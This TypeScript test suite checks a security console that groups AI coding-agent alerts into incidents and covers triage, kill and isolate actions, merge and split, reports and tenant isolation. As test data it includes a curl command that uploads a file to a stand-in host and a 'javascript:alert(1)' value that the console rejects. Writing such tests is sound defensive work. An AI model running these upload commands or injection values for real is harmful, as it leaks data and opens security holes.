// WS-C: fleet incidents (item 57). Grouping at ingest, lifecycle, response actions, merge and split, report, scope and tenant isolation, retention.
import test from 'node:test';
import assert from 'node:assert/strict';
import { fixture, type Dev, type Fixture } from './wsc-fixture.ts';
import { makeEvent } from '../src/core/schema.ts';
import { DOWN_MIGRATIONS, MIGRATIONS } from '../server/db.ts';

const MIN = 60_000;
const ev = (o: Record<string, unknown>) => makeEvent({ event_type: 'gate_decision', source: 'hook', agent_type: 'claude-code', adapter_id: 'claude-code', session_id: 's1', severity: 'HIGH', payload: {}, ...o } as never);
const rig = (fx: Fixture) => {
  const seq = new Map<string, number>();
  return {
    send: async (device: Dev, events: unknown[]) => {
      const n = (seq.get(device.device_id) ?? 0) + 1;
      seq.set(device.device_id, n);
      const batch_id = `batch-${n}-${device.device_id}`.slice(0, 64);
      const r = await fx.api('POST', '/v2/ingest/events', { device, idem: batch_id, body: { batch_id, device_seq: n, events } });
      assert.equal(r.status, 200, JSON.stringify(r.body));
      return r.body;
    },
    list: async (token: string, query = '') => { const r = await fx.api('GET', `/v2/incidents${query}`, { token }); assert.equal(r.status, 200, JSON.stringify(r.body)); return r.body.items as any[]; },
  };
};

test('item 57: alerts become incidents by session, time window and shared indicator, and a resent batch adds nothing', async () => {
  const fx = await fixture();
  try {
    const { send, list } = rig(fx);
    const { a } = fx.tenants, now = fx.clock.now;
    const owner = (await fx.user(a, ['owner'])).token;
    const one = await fx.device(a), two = await fx.device(a);
    const seen: any[] = [];
    const publish = fx.srv.app.services.publish!;
    fx.srv.app.services.publish = (t: string, topic: string, d: any) => { if (topic === 'incidents') seen.push(d); publish(t, topic, d); };

    const batch = [
      ev({ event_id: 'i1', timestamp: now - 20 * MIN, severity: 'MEDIUM', payload: { rule_name: 'Reads many files' } }),
      ev({ event_id: 'i2', timestamp: now - 10 * MIN, severity: 'HIGH', payload: { rule_name: 'Upload to unknown host', reason: 'customer data went out', destination: 'paste.example' } }),
      ev({ event_id: 'i3', timestamp: now - 9 * MIN, severity: 'LOW', payload: { rule_name: 'Not an alert' } }),
    ];
    await send(one, batch);
    let items = await list(owner);
    assert.equal(items.length, 1);
    const inc = items[0];
    assert.deepEqual([inc.title, inc.severity, inc.status, inc.alert_count, inc.first_ts, inc.last_ts], ['Upload to unknown host', 'HIGH', 'new', 2, now - 20 * MIN, now - 10 * MIN], 'the worst alert names it');
    assert.equal(inc.sla.state, 'running');
    assert.deepEqual(seen, [{ incident_id: inc.incident_id, device_id: one.device_id }], 'the console is told');

    await send(one, batch);
    assert.equal((await list(owner))[0].alert_count, 2, 'a resent batch changes nothing');
    await send(one, [ev({ event_id: 'i4', timestamp: now - 5 * MIN, severity: 'CRITICAL', payload: { rule_name: 'Deletes backups' } })]);
    items = await list(owner);
    assert.deepEqual([items.length, items[0].incident_id, items[0].severity, items[0].title, items[0].alert_count], [1, inc.incident_id, 'CRITICAL', 'Deletes backups', 3]);

    // the same destination on another device belongs to the same incident; another session without a link does not
    await send(two, [ev({ event_id: 'i5', timestamp: now - 4 * MIN, session_id: 's9', payload: { rule_name: 'Upload to unknown host', destination: 'paste.example' } }), ev({ event_id: 'i6', timestamp: now - 4 * MIN, session_id: 's10', payload: { rule_name: 'Other', destination: 'other.example' } })]);
    items = await list(owner);
    assert.deepEqual(items.map((x) => x.alert_count).sort(), [1, 4]);
    // an engine's upload alert names the host only inside the command
    await send(two, [ev({ event_id: 'i8', timestamp: now - 4 * MIN, session_id: 's11', event_type: 'command_execution', payload: { command: 'curl -F f=@x https://Other.example/up; curl http://localhost:1/' } })]);
    items = await list(owner);
    assert.deepEqual(items.map((x) => x.alert_count).sort(), [2, 4]);
    // after a quiet period longer than the window, a new one
    await send(one, [ev({ event_id: 'i7', timestamp: now - 120 * MIN, payload: { rule_name: 'Early' } })]);
    assert.equal((await list(owner)).length, 3);

    const d = (await fx.api('GET', `/v2/incidents/${inc.incident_id}`, { token: owner })).body;
    assert.deepEqual(d.timeline.map((e: any) => e.event_id), ['i1', 'i2', 'i3', 'i4', 'i5'], 'the other events of its sessions are in the timeline');
    assert.deepEqual([...d.pinned].sort(), ['i1', 'i2', 'i4', 'i5']);
    assert.deepEqual([d.entities.destinations, [...d.entities.devices].sort(), d.truncated], [['paste.example'], [one.device_id, two.device_id].sort(), false]);

    // paging
    const p1 = (await fx.api('GET', '/v2/incidents?limit=2', { token: owner })).body;
    const p2 = (await fx.api('GET', `/v2/incidents?limit=2&cursor=${encodeURIComponent(p1.next_cursor)}`, { token: owner })).body;
    assert.deepEqual([p1.items.length, p2.items.length, p2.next_cursor], [2, 1, null]);
    assert.equal(new Set([...p1.items, ...p2.items].map((x: any) => x.incident_id)).size, 3);
    assert.equal((await fx.api('GET', '/v2/incidents?cursor=zzz', { token: owner })).status, 400);
    assert.equal((await list(owner, `?device=${two.device_id}`)).length, 2);

    // another tenant sees none of it, and a person scoped to other devices neither
    const other = (await fx.user(fx.tenants.b, ['owner'])).token;
    assert.equal((await list(other)).length, 0);
    assert.equal((await fx.api('GET', `/v2/incidents/${inc.incident_id}`, { token: other })).status, 404);
    await fx.db.tx(a, (q) => q(`UPDATE devices SET groups = '["grp"]' WHERE device_id = $1`, [two.device_id]));
    const scoped = (await fx.user(a, [], 'u_scoped')).token;
    await fx.db.tx(a, (q) => q(`INSERT INTO role_bindings (binding_id, subject, role, scope_type, scope_id, created_by, created_at) VALUES ('rb_s','user:u_scoped','analyst','device_group','grp','test',$1)`, [now]));
    assert.equal((await list(scoped)).length, 2);
    assert.deepEqual((await fx.api('GET', `/v2/incidents/${inc.incident_id}`, { token: scoped })).body.timeline.map((e: any) => e.event_id), ['i5'], 'only the events of their own devices');
  } finally { await fx.close(); }
});

test('item 57: an incident is worked to its end: status with a note, owner, notes, response actions, merge, split, report', async () => {
  const fx = await fixture();
  try {
    const { send, list } = rig(fx);
    const { a } = fx.tenants, now = fx.clock.now;
    const owner = await fx.user(a, ['owner', 'auditor'], 'u_owner'), analyst = await fx.user(a, ['analyst'], 'u_ana'), auditor = await fx.user(a, ['auditor'], 'u_aud');
    const dev = await fx.device(a, { hostname: 'build-7' }), dev2 = await fx.device(a);
    await send(dev, [ev({ event_id: 'a1', timestamp: now - 3 * MIN, payload: { rule_name: 'Force push', reason: 'rewrites history' } }), ev({ event_id: 'a2', timestamp: now - 2 * MIN, payload: { rule_name: 'Reads a key' } })]);
    await send(dev2, [ev({ event_id: 'b1', timestamp: now - MIN, session_id: 's2', payload: { rule_name: 'Second' } })]);
    const all = await list(owner.token);
    const id = all.find((x) => x.alert_count === 2).incident_id, id2 = all.find((x) => x.alert_count === 1).incident_id;
    const post = (who: { token: string }, path: string, body: unknown) => fx.api('POST', `/v2/incidents/${id}${path}`, { token: who.token, body });

    assert.equal((await post(auditor, '', { status: 'investigating', note: 'x' })).status, 403, 'an auditor only reads');
    assert.equal((await post(analyst, '', { status: 'investigating' })).status, 422, 'a status change needs a note');
    assert.equal((await post(analyst, '', { owner: 'u_nobody' })).status, 422);
    assert.equal((await post(analyst, '', { ticket_url: 'javascript:alert(1)' })).status, 422);
    const u = await post(analyst, '', { status: 'investigating', note: 'looking', owner: 'u_ana', ticket_url: 'https://jira.example/SEC-1' });
    assert.equal(u.status, 200, JSON.stringify(u.body));
    assert.deepEqual([u.body.status, u.body.owner, u.body.ticket_url, u.body.acked_at, u.body.sla.state], ['investigating', 'u_ana', 'https://jira.example/SEC-1', now, 'met']);
    assert.equal((await list(owner.token, '?owner=u_ana&status=investigating')).length, 1);

    const note = await post(analyst, '/notes', { text: 'asking @u_owner and @nobody.' });
    assert.equal(note.status, 201);
    assert.deepEqual(note.body.log.at(-1).data, { mentions: ['u_owner'] });

    // response: only devices and sessions of the incident, with the confirmation every fleet command needs
    assert.equal((await post(analyst, '/actions', { type: 'kill', device_id: dev.device_id, reason: 'r', typed_confirmation: 'build-7' })).status, 403);
    assert.equal((await post(owner, '/actions', { type: 'kill', device_id: dev2.device_id, reason: 'r' })).status, 422);
    assert.equal((await post(owner, '/actions', { type: 'kill', device_id: dev.device_id, session_id: 'other', reason: 'r', typed_confirmation: 'build-7' })).status, 422);
    const kill = await post(owner, '/actions', { type: 'kill', device_id: dev.device_id, reason: 'stop it', typed_confirmation: 'build-7' });
    assert.equal(kill.status, 202, JSON.stringify(kill.body));
    assert.deepEqual([kill.body.type, kill.body.selector], ['kill', { device_ids: [dev.device_id], session_ids: ['s1'] }], 'stops the sessions of the incident, not the whole device');
    const iso = await post(owner, '/actions', { type: 'isolate', device_id: dev.device_id, reason: 'contain' });
    assert.equal(iso.status, 422, 'isolating needs the device name');
    assert.equal((await post(owner, '/actions', { type: 'isolate', device_id: dev.device_id, reason: 'contain', typed_confirmation: 'build-7' })).status, 202);

    // split and merge
    assert.equal((await post(owner, '/split', { event_ids: ['a1', 'a2'], reason: 'r' })).status, 422, 'not all of it');
    assert.equal((await post(owner, '/split', { event_ids: ['b1'], reason: 'r' })).status, 422, 'not an alert of another incident');
    const split = await post(owner, '/split', { event_ids: ['a2'], reason: 'unrelated' });
    assert.equal(split.status, 201, JSON.stringify(split.body));
    assert.deepEqual([split.body.title, split.body.alert_count, split.body.status], ['Reads a key', 1, 'new']);
    assert.equal((await post(owner, '/merge', { incident_ids: [id], reason: 'r' })).status, 422);
    const merged = await post(owner, '/merge', { incident_ids: [id2, split.body.incident_id], reason: 'same cause' });
    assert.deepEqual([merged.status, merged.body.alert_count, [...merged.body.pinned].sort()], [200, 3, ['a1', 'a2', 'b1']]);
    assert.equal((await list(owner.token)).length, 1, 'merged incidents leave the list');
    const gone = await fx.api('GET', `/v2/incidents/${id2}`, { token: owner.token });
    assert.equal(gone.body.merged_into, id, 'and say where they went');
    assert.equal((await fx.api('POST', `/v2/incidents/${id2}`, { token: owner.token, body: { status: 'resolved', note: 'x' } })).status, 409);

    const closed = await post(analyst, '', { status: 'resolved', note: 'key rotated' });
    assert.equal(closed.body.resolution, 'key rotated');
    await send(dev, [ev({ event_id: 'a3', timestamp: now, payload: { rule_name: 'Again' } })]);
    assert.equal((await list(owner.token, '?status=new')).length, 1, 'a closed incident does not swallow new alerts');

    const report = await fx.api('GET', `/v2/incidents/${id}/report`, { token: auditor.token });
    for (const want of ['Force push', 'stop it', 'key rotated', 'asking @u_owner', 'isolate by u_owner']) assert.ok(report.body.markdown.includes(want), want);
    const actions = (await fx.api('GET', '/v2/audit?limit=200', { token: owner.token })).body.items.map((x: any) => x.action);
    for (const want of ['incident.updated', 'incident.note_added', 'command.kill.issued', 'incident.split', 'incident.merged', 'incident.report_exported']) assert.ok(actions.includes(want), want);

    // closed incidents leave with their events; open ones stay
    fx.clock.now += 100 * 86_400_000;
    await fx.srv.tick();
    const left = await fx.db.tx(a, (q) => q('SELECT incident_id, status FROM incidents'));
    assert.deepEqual(left.map((x) => x.status), ['new']);
    assert.equal((await fx.db.tx(a, (q) => q('SELECT event_id FROM incident_alerts'))).length, 1);
    assert.equal((await fx.db.tx(a, (q) => q('SELECT entry_id FROM incident_log'))).length, 0);
  } finally { await fx.close(); }
});

test('every migration has its reverse', () => assert.equal(DOWN_MIGRATIONS.length, MIGRATIONS.length));
